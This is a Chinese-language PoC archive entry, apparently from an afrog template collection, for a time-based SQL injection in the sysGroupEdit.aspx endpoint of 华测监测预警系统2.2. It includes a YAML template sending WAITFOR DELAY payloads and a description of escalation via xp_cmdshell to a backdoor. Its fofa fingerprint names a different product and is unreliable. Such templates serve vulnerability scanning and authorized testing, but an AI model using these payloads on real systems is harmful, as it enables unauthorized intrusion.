---
title: 'huace-sysgoupedit-sqli: 华测监测预警系统2.2 sysGroupEdit.aspx SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 华测监测预警系统2.2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huace-sysgoupedit-sqli.yaml
biupoc_url: https://poc.biu.life/ti/7atkBCOLhJoQHX06Oaq0VVncqLCXiSRigc_7qVEexYQ-p2UqppshMdeKQtvV4QnY1D0jxYFoCCcJPeduQFYn-Fa2x7GzW6vfXSUO2xgfnbD0_Y5ZboYjgZYvz04I0ZLuY72U_zCkkRYr9hMH
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/25
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3UserEdit.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/2896421.html
- https://cn-sec.com/archives/2875728.html
- https://cn-sec.com/archives/tag/%E5%8D%8E%E6%B5%8B
---

# huace-sysgoupedit-sqli: 华测监测预警系统2.2 sysGroupEdit.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7atkBCOLhJoQHX06Oaq0VVncqLCXiSRigc_7qVEexYQ-p2UqppshMdeKQtvV4QnY1D0jxYFoCCcJPeduQFYn-Fa2x7GzW6vfXSUO2xgfnbD0_Y5ZboYjgZYvz04I0ZLuY72U_zCkkRYr9hMH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华测监测预警系统2.2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

华测监测预警系统2.2 sysGroupEdit.aspx接口存在SQL注入漏洞，未经身份验证的攻击者通过漏洞执行任意SQL语句，调用xpcmdshell写入后门文件，执行任意代码，从而获取到服务器权限。fofa: app="金和网络-金和OA"

## PoC

```yaml
id: huace-sysgoupedit-sqli

info:
  name: 华测监测预警系统2.2 sysGroupEdit.aspx SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    华测监测预警系统2.2 sysGroupEdit.aspx接口存在SQL注入漏洞，未经身份验证的攻击者通过漏洞执行任意SQL语句，调用xpcmdshell写入后门文件，执行任意代码，从而获取到服务器权限。
    fofa: app="金和网络-金和OA"
  reference:
    - https://cn-sec.com/archives/4330220.html
  tags: huace,sqli
  created: 2025/08/06

rules:
  r0:
    request:
      method: GET
      path: /Web/SysManage/sysGroupEdit.aspx?&ID=1';WAITFOR+DELAY+'0:0:5'--
    expression: response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: GET
      path: /Web/SysManage/sysGroupEdit.aspx?&ID=1';WAITFOR+DELAY+'0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_huace-sysgoupedit-sqli-华测监测预警系统2-2-sysgroupedit-aspx-sql注入漏洞.yaml`](../../pocs/2025/2025_huace-sysgoupedit-sqli-华测监测预警系统2-2-sysgroupedit-aspx-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huace-sysgoupedit-sqli.yaml
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/25
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3UserEdit.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/2896421.html
- https://cn-sec.com/archives/2875728.html
- https://cn-sec.com/archives/tag/%E5%8D%8E%E6%B5%8B
